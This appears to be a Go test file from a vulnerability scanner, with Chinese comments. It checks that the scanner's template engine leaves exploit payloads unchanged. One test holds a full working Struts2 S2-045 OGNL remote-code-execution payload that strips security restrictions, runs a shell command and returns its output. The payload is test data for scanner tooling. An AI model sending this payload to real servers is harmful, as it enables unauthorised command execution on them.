package scanVuln

// template_barecall_test.go —— 裸函数调用识别的边界护栏（2026-09-20）
//
// 背景（真实事故）：模版里写 Struts2 的 OGNL payload 时，payload 正文包含
// "@java.lang.System@getProperty('os.name').toLowerCase().contains('win')"，
// 其中 ".contains(" 与内置模板函数 contains 同名，被裸函数调用求值阶段替换成了 "false"，
// payload 被静默改坏——目标收到非法 OGNL，漏洞永远打不出来，而且全程没有任何报错。
//
// 修复口径：函数名前面是 '.' / '@' / ':' / '$' / 标识符字符时，一律视为 payload 正文
// （成员访问、命名空间访问、变量后缀），不当作模板函数调用。
// 本测试同时锁住"修复没有把正常用法一起禁掉"：行首/空白后的 func(...) 必须仍然被求值。

import "testing"

func TestBareCallNotConfusedWithMemberAccess(t *testing.T) {
	te := newTemplateEngine()
	ctx := newTemplateContext()
	ctx.set("a", "hello")
	ctx.set("b", "ell")

	// 1) 正常用法必须仍然求值（回归保护：别把模板函数一起禁掉）
	if out, err := te.Render("len($a)", ctx); err != nil || out != "5" {
		t.Fatalf("行首裸函数调用应被求值，得到 %q err=%v", out, err)
	}
	if out, err := te.Render("x=contains($a, $b)", ctx); err != nil || out != "x=true" {
		t.Fatalf("空白后的裸函数调用应被求值，得到 %q err=%v", out, err)
	}

	// 2) 成员访问形式必须原样保留（本次修复的核心）
	for _, payload := range []string{
		".contains('win')",
		"@java.lang.System@getProperty('os.name').toLowerCase().contains('win')",
		"obj.len(x)",
		"myContains(a, b)",
	} {
		out, err := te.Render(payload, ctx)
		if err != nil {
			t.Fatalf("payload %q 渲染报错: %v", payload, err)
		}
		if out != payload {
			t.Fatalf("payload %q 被改写成 %q（成员访问/命名空间访问不得被当成模板函数）", payload, out)
		}
	}

	// 变量替换本身仍要生效，但后面的 .contains( 不能被求值
	if out, err := te.Render("$a.contains(b)", ctx); err != nil || out != "hello.contains(b)" {
		t.Fatalf("$a.contains(b) 应只替换变量、不求值成员方法，得到 %q err=%v", out, err)
	}
}

// TestStruts2OgnlPayloadSurvivesRender 用真实 S2-045 Content-Type payload 端到端验证：
// 整段 OGNL 经模板渲染后必须逐字节不变（除了 $var / {{...}} 之外不许有任何改写）。
func TestStruts2OgnlPayloadSurvivesRender(t *testing.T) {
	const ognl = "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)." +
		"(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container'])." +
		"(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))." +
		"(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear())." +
		"(#context.setMemberAccess(#dm)))).(#cmd='id')." +
		"(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))." +
		"(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds))." +
		"(#p.redirectErrorStream(true)).(#process=#p.start())." +
		"(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))." +
		"(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"

	te := newTemplateEngine()
	out, err := te.Render(ognl, newTemplateContext())
	if err != nil {
		t.Fatalf("OGNL payload 渲染报错: %v", err)
	}
	if out != ognl {
		t.Fatalf("OGNL payload 被模板引擎改写：\n原始: %s\n渲染: %s", ognl, out)
	}
}
